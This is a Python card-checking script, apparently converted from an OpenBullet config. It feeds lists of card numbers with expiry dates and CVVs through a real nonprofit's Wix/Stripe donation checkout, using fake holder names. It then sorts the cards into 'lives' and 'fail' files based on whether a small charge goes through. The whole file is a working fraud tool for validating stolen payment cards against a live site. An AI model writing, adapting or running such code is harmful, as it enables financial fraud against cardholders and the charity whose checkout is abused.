#!/usr/bin/env python3
import os
import sys
import uuid
import requests

if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

LIVES_FILE = os.path.join(DATA_DIR, "lives.txt")
FAIL_FILE = os.path.join(DATA_DIR, "fail.txt")

COSTO_SUCCESS = 5.0
COSTO_FAIL = 0.5


def parse_lr(source, left, right):
    """Emula la función PARSE LR de OpenBullet / SilverBullet."""
    try:
        start = source.index(left) + len(left)
        end = source.index(right, start)
        return source[start:end]
    except ValueError:
        return ""


def parse_json_key(data, target_key):
    """Emula la función PARSE JSON recursiva por clave."""
    if isinstance(data, dict):
        if target_key in data:
            return data[target_key]
        for v in data.values():
            res = parse_json_key(v, target_key)
            if res is not None:
                return res
    elif isinstance(data, list):
        for item in data:
            res = parse_json_key(item, target_key)
            if res is not None:
                return res
    return None


def procesar_tarjeta_api(linea_cc):
    """Traducción exacta de la lógica, requests, headers y payloads del archivo .loli."""
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0]
        mm = int(cc_partes[1])
        yyyy = int(cc_partes[2])
        ccv = cc_partes[3]
    except (IndexError, ValueError):
        return False, "Formato incorrecto en la línea de tarjeta"

    session = requests.Session()

    try:
        # 1. #get_token
        r1 = session.get(
            "https://www.ecopil.org/_api/v1/access-tokens",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        tokencart = parse_lr(r1.text, '"intId":-666,"accessToken":"', '"},"')
        tokee4444 = parse_lr(r1.text, '"intId":27,"accessToken":"', '"},"')
        print(f"[DEBUG r1] status={r1.status_code} | tokencart_ok={bool(tokencart)} | tokee4444_ok={bool(tokee4444)} | len={len(r1.text)}")
        if not tokencart or not tokee4444:
            print(f"[DEBUG r1 body] {r1.text[:300]}")

        # 2. #GET_TOKEN_FINAL
        r2 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
            data='{"cartId":"8b68ca0b-0467-4859-9d7a-4911045c239c"}',
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        try:
            price_verification_token = parse_json_key(r2.json(), "priceVerificationToken") or ""
        except Exception:
            price_verification_token = ""
        print(f"[DEBUG r2] status={r2.status_code} | price_verification_token_ok={bool(price_verification_token)} | body={r2.text[:200]}")

        # 3. #GEN_TOKEN_CC
        payload_r3 = f'{{"cvv":"{ccv}","creditCard":{{"number":"{cc}","expiration":{{"month":{mm},"year":{yyyy}}},"additionalInformation":{{"holderName":"juan perez lopez"}},"billingAddress":{{}}}}}}'
        r3 = session.post(
            "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
            data=payload_r3,
            headers={
                "Host": "cashier-pci.wixapps.net",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://cashier-pci.wixapps.net",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
                "Connection": "keep-alive"
            },
            timeout=20
        )
        print(f"[DEBUG r3] status={r3.status_code} | body={r3.text[:250]}")

        # KEYCHECK tras #GEN_TOKEN_CC
        if '{"message":"Unexpected Payments exception","details":{}}' in r3.text or '{"message":"Could not parse JSON","details":{}}' in r3.text:
            msg_fail = "Unexpected Payments exception / Could not parse JSON"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_fail}\n")
            return False, msg_fail

        if '{"token":{"token":"' not in r3.text:
            msg_fail = r3.text[:120] if r3.text else "Error al tokenizar tarjeta"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_fail}\n")
            return False, msg_fail

        token = parse_lr(r3.text, '{"token":{"token":"', '","')
        print(f"[DEBUG r3 token] token_ok={bool(token)} | val={token[:20] if token else ''}")

        # 4. #idd2 & #get_visitor_id
        idd2 = str(uuid.uuid4())
        r4 = session.get(
            f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        try:
            visitor_id2 = parse_json_key(r4.json(), "visitorId") or ""
        except Exception:
            visitor_id2 = ""
        print(f"[DEBUG r4] status={r4.status_code} | visitor_id2_ok={bool(visitor_id2)} | visitor_id2={visitor_id2}")

        # 5. #GET_NAME
        r5 = session.get(
            "https://randomuser.me/api/?nat=es",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        try:
            r5_json = r5.json()
            first = parse_json_key(r5_json, "first") or ""
            last = parse_json_key(r5_json, "last") or ""
        except Exception:
            first, last = "", ""
        print(f"[DEBUG r5] status={r5.status_code} | first={first} | last={last}")

        # 6. #TOKEN_V2
        payload_r6 = f'{{"details":{{"paymentMethod":"creditCard","billingAddress":{{}},"redirectTarget":"EMBEDDED","installments":1,"card":{{"numberToken":"{token}","securityCodeToken":"{token}","holderName":"edgar lopez","expiryMonth":{mm},"expiryYear":{yyyy}}},"buyerInfo":{{"buyerId":"{visitor_id2}","buyerLanguage":"es"}},"clientInfo":{{"deviceFingerprint":"1fffc3f1c05eca4eb6255ae6ff1d3873"}}}}}}'
        r6 = session.post(
            "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
            data=payload_r6,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%2257b37c76-d128-476c-9949-f375e9a198d1%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/checkout?checkoutId=d3ee52e4-2725-4979-9674-d475eadaaf52&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        try:
            details_id = parse_json_key(r6.json(), "detailsId") or ""
        except Exception:
            details_id = ""
        print(f"[DEBUG r6] status={r6.status_code} | details_id_ok={bool(details_id)} | details_id={details_id} | body={r6.text[:250]}")

        # 7. #CARRO_TOKEN
        payload_r7 = '{"cart":{"settings":{"lockGiftCard":true,"lockCouponCode":true},"source":{"channelType":"OTHER_PLATFORM"}},"catalogItems":[{"catalogReference":{"appId":"333b456e-dd48-4d6b-b32b-9fd48d74e163","catalogItemId":"2c882aa1-c6c2-4e62-b524-c300209c357f","options":{"amount":50,"frequency":"ONE_TIME"}},"quantity":1}]}'
        r7 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts",
            data=payload_r7,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Authorization": tokencart,
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        carrotok = parse_lr(r7.text, '{"id":"', '","createdDate"')
        print(f"[DEBUG r7] status={r7.status_code} | carrotok_ok={bool(carrotok)} | carrotok={carrotok} | body={r7.text[:250]}")

        # 8. #TESTEAR_CC
        payload_r8 = f'{{"cartId":"{carrotok}","priceVerificationToken":"{price_verification_token}","paymentToken":"{details_id}","redirectUrls":{{"errorUrl":"https://www.eorg/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error","cancelUrl":"https://www.ecopil.org/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel","successUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f","pendingUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"}},"savePaymentMethod":false,"delayCapture":false}}'
        r8 = session.post(
            f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carrotok}/place-order",
            data=payload_r8,
            headers={
                "Host": "www.ecopil.org",
                "X-Time-Budget": "30000",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=30
        )
        print(f"[DEBUG r8] status={r8.status_code} | len={len(r8.text)} | body={r8.text[:400]}")

        # Capturas #description y #completed
        description = None
        completed = None
        try:
            r8_json = r8.json()
            description = parse_json_key(r8_json, "description")
            completed = parse_json_key(r8_json, "completed")
        except Exception:
            pass
        print(f"[DEBUG r8 parsed] description={description} | completed={completed}")

        # KEYCHECK final
        if 'description":"Invalid payment status: DECLINED"' in r8.text:
            msg_res = str(description) if description else "Invalid payment status: DECLINED"
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_res}\n")
            return False, msg_res

        if '"completed":true}' in r8.text or "paymentResponseToken" in r8.text:
            msg_res = f"completed={completed}" if completed is not None else "Approved (paymentResponseToken)"
            if description:
                msg_res += f" | {description}"
            with open(LIVES_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {msg_res}\n")
            return True, msg_res

        # Respuesta no esperada / otro rechazo
        msg_res = str(description) if description else (r8.text[:120] if r8.text else "Declined / Respuesta desconocida")
        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {msg_res}\n")
        return False, msg_res

    except Exception as e:
        err_msg = f"Error en petición: {e}"
        print(f"[DEBUG exception] {err_msg}")
        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg}\n")
        return False, err_msg
